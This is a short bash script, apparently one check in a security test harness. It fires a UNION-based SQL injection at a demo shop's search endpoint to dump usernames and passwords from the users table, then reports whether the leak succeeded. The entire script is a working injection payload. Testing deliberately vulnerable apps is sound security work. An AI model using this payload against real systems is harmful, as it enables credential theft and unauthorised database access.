#!/usr/bin/env bash
# UNION-based SQL injection against the demo shop search (leaks the users table).
set -uo pipefail
. "$(dirname "$0")/_common.sh"
parse_target "$@"

out=$(curl -s -m 10 -w '\n%{http_code}' -G --data-urlencode "q=zzz' UNION SELECT id, username || ':' || password, 0 FROM users--" "$TARGET/search")
code=$(printf '%s' "$out" | tail -n1)
body=$(printf '%s' "$out" | sed '$d')
worked=no; printf '%s' "$body" | grep -q 'admin:admin123' && worked=yes
echo "sqli_union      $(classify "$code" "$worked")"
